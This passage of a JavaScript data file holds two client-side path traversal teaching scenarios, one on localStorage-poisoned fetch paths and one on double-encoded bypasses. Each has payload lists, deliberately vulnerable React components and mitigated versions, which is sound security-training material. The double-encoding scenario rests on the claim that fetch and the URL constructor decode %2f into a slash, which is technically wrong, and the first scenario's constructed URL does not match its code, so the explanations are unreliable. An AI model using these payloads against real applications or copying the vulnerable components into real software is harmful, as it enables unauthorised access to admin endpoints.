      '../admin',
      '../../internal/config',
      '../users/1/../../admin',
    ],
    constructedUrl: '/api/../admin/data',
    resolvedPath: '/admin/data',
    impact:
      'Persistent CSPT: after an initial XSS or storage manipulation sets the malicious path, every subsequent page load triggers the traversal. The attack persists across sessions until localStorage is cleared. Authenticated requests reach unintended admin endpoints on every visit.',
    why:
      'localStorage values are treated as trusted application state, but they can be written by any JavaScript running on the same origin (e.g., via XSS). Reading them without validation and interpolating into fetch() paths creates a persistent traversal primitive.',
    exploitation:
      "XSS vulnerability (possibly on a less-secured page of the same origin) writes: localStorage.setItem('apiBasePath', '../admin'). On subsequent visits to the main application, fetch('/api/../admin/data') resolves to GET /admin/data. The XSS is no longer needed; the traversal is persistent.",
    vulnerableCode: `// VULNERABLE - CSPT-09
import { useEffect, useState } from 'react';

export function ConfigurableDataLoader() {
  const [data, setData] = useState(null);

  useEffect(() => {
    // VULNERABILITY: localStorage value used directly in fetch path.
    // If an attacker has written to localStorage (via XSS), this
    // creates a persistent CSPT on all future page loads.
    const basePath = localStorage.getItem('apiBasePath') ?? 'data';
    fetch(\`/api/\${basePath}/records\`)
      .then(res => res.json())
      .then(setData);
  }, []);

  return <pre>{JSON.stringify(data, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-09
import { useEffect, useState } from 'react';

const ALLOWED_BASE_PATHS = new Set(['data', 'analytics', 'reports']);
const SAFE_PATH_PATTERN = /^[a-z][a-z0-9-]*$/;

export function ConfigurableDataLoader() {
  const [data, setData] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    const raw = localStorage.getItem('apiBasePath');

    // Treat localStorage values with same distrust as URL parameters.
    if (!raw || !SAFE_PATH_PATTERN.test(raw) || !ALLOWED_BASE_PATHS.has(raw)) {
      // Fallback to a safe default; do not use the stored value.
      localStorage.removeItem('apiBasePath');
      setError('Stored path configuration is invalid and has been cleared.');
      return;
    }

    fetch(\`/api/\${raw}/records\`)
      .then(res => res.json())
      .then(setData)
      .catch(() => setError('Failed to load records.'));
  }, []);

  if (error) return <p>{error}</p>;
  return <pre>{JSON.stringify(data, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'localStorage values must be validated with the same rigor as URL parameters. The mitigation applies an allowlist check, removes invalid stored values (preventing persistence), and falls back to a safe default. This breaks the persistence mechanism of the traversal.',
    hardening: [
      'Prefer server-side configuration over client-side localStorage for API routing.',
      'Set a strict Content-Security-Policy to reduce XSS risk, which is the primary vector for poisoning localStorage.',
      'Use subresource integrity and avoid loading third-party scripts that could access localStorage.',
    ],
    references: [
      {
        label: 'MDN - Window.localStorage',
        url: 'https://developer.mozilla.org/en-US/docs/Web/API/Window/localStorage',
      },
      {
        label: 'PortSwigger - DOM-based vulnerabilities',
        url: 'https://portswigger.net/web-security/dom-based',
      },
    ],
  },

  // ----------------------------------------------------------------
  {
    id: 'CSPT-10',
    slug: 'double-encoding-traversal',
    title: 'Double-Encoded Traversal Bypass',
    category: CATEGORIES.ADVANCED,
    severity: SEVERITIES.HIGH,
    description:
      'An application validates the raw URL parameter for traversal sequences, but decodes it only once before constructing the fetch URL. A double-encoded payload (%252e%252e%252f) passes validation (raw string contains no ".." or "/"), then decodes to a single-encoded form (%2e%2e%2f), which the fetch URL constructor further decodes to "../", resulting in traversal.',
    source: 'URL path parameter',
    sink: 'fetch()',
    payloads: [
      '%252e%252e%252fadmin',
      '%252e%252e%252f%252e%252e%252fadmin',
      '..%252fadmin',
      '%252e%252e/admin',
    ],
    constructedUrl: '/api/files/%252e%252e%252fadmin',
    resolvedPath: '/api/admin (after double-decode by URL constructor)',
    impact:
      'Bypasses single-decode validation logic. The application believes the input is safe because the raw value shows no traversal characters, but the URL constructor performs an additional decode step, resulting in a traversal that the guard missed.',
    why:
      "The URL constructor (new URL()) and fetch() perform percent-decoding internally before resolving path segments. If the application validates the raw (still-encoded) parameter and then passes it to fetch(), a double-encoded payload evades the validator but is still decoded by fetch's URL resolver, producing '../'.",
    exploitation:
      "Attacker requests /files/%252e%252e%252fadmin. Server delivers the page (no server-side block since %25 is a literal percent sign, not a path separator). React reads the param (decoded once by React Router) as %2e%2e%2fadmin. App's naive check looks for '..' in '%2e%2e%2fadmin' -- not found, passes. fetch('/api/files/%2e%2e%2fadmin') is called. URL constructor decodes %2e%2e%2f to '../', resolves to /api/admin.",
    vulnerableCode: `// VULNERABLE - CSPT-10
import { useParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

export function FileViewer() {
  const { fileId } = useParams();
  const [content, setContent] = useState(null);

  useEffect(() => {
    // FLAWED VALIDATION: only checks for literal '..' and '/'
    // Does not account for percent-encoded variants.
    if (fileId.includes('..') || fileId.includes('/')) {
      console.warn('Traversal attempt detected');
      return;
    }

    // VULNERABILITY: fileId may still contain %2e%2e%2f which the URL
    // constructor will decode to '../', bypassing the check above.
    fetch(\`/api/files/\${fileId}\`)
      .then(res => res.json())
      .then(setContent);
  }, [fileId]);

  return <pre>{JSON.stringify(content, null, 2)}</pre>;
}`,
    mitigatedCode: `// MITIGATED - CSPT-10
import { useParams } from 'react-router-dom';
import { useEffect, useState } from 'react';

const SAFE_FILE_ID = /^[a-zA-Z0-9_.-]{1,128}$/;
// Reject any IDs that contain dot-dot sequences even after normalization.
const TRAVERSAL_PATTERN = /(\\.\\.)/;

function isTraversalFree(value) {
  // Decode repeatedly until stable, then check.
  let prev = value;
  let decoded = value;
  for (let i = 0; i < 3; i++) {
    try { decoded = decodeURIComponent(prev); } catch { break; }
    if (decoded === prev) break;
    prev = decoded;
  }
  return !TRAVERSAL_PATTERN.test(decoded) && !decoded.includes('/');
}

export function FileViewer() {
  const { fileId } = useParams();
  const [content, setContent] = useState(null);
  const [error, setError] = useState(null);

  useEffect(() => {
    // Step 1: allowlist pattern check on raw value.
    if (!SAFE_FILE_ID.test(fileId)) {
      setError('Invalid file identifier.');
      return;
    }

    // Step 2: decode-to-stable and verify no traversal survives.
    if (!isTraversalFree(fileId)) {
      setError('Traversal sequence detected after normalization.');
      return;
    }

    fetch(\`/api/files/\${fileId}\`)
      .then(res => res.json())
      .then(setContent)
      .catch(() => setError('Failed to retrieve file.'));
  }, [fileId]);

  if (error) return <p>{error}</p>;
  return <pre>{JSON.stringify(content, null, 2)}</pre>;
}`,
    mitigationExplanation:
      'The mitigation applies iterative decoding until the value is stable, then checks for traversal sequences in the fully-decoded form. This prevents double-encoding bypasses. Additionally, the allowlist character set rejects percent signs and dots in combinations that could form traversal sequences.',
    hardening: [
      'The most reliable defense is an allowlist that never permits dot or slash characters at all, regardless of encoding.',
      'Validate on the server side using fully-decoded path values.',
      'Log and alert on repeated validation failures from the same source IP.',
    ],
    references: [
      {
        label: 'OWASP - Double Encoding',
        url: 'https://owasp.org/www-community/Double_Encoding',
      },
      {
        label: 'MDN - decodeURIComponent',
        url: 'https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/decodeURIComponent',
      },
    ],
  },
];

export default scenarios;

export function getScenarioBySlug(slug) {
  return scenarios.find(s => s.slug === slug) ?? null;
}

export function getScenariosByCategory(category) {
  return scenarios.filter(s => s.category === category);
}
